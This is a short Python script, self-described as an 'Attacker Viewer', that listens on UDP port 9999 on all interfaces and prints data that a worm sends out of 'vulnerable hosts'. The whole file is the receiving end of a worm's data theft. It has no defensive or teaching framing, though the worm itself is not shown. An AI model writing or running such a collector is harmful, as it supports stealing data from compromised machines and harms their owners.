import socket

def start_viewer():
    # Define the IP and Port to listen on
    # 0.0.0.0 means listen on all available network interfaces
    LISTEN_IP = "0.0.0.0"
    PORT = 9999
    
    # Create a UDP socket
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    
    try:
        s.bind((LISTEN_IP, PORT))
        print(f"[*] Attacker Viewer Active")
        print(f"[*] Listening for worm exfiltration on port {PORT}...")
        print("-" * 50)
    except Exception as e:
        print(f"[!] Could not bind to port: {e}")
        return

    while True:
        try:
            # Receive data from the worm
            data, addr = s.recvfrom(65535)
            
            print(f"\n[!] INCOMING DATA FROM VULNERABLE HOST ({addr[0]})")
            
            # The worm prefixes data with "[Source -> Dest] DATA: "
            # We try to decode it as UTF-8 for readability
            try:
                decoded_msg = data.decode('utf-8', errors='replace')
                print(decoded_msg)
            except Exception:
                print(f"Raw Hex: {data.hex()}")
                
            print("-" * 30)
            
        except KeyboardInterrupt:
            print("\n[*] Shutting down viewer...")
            break
        except Exception as e:
            print(f"[!] Error receiving data: {e}")

if __name__ == '__main__':
    start_viewer()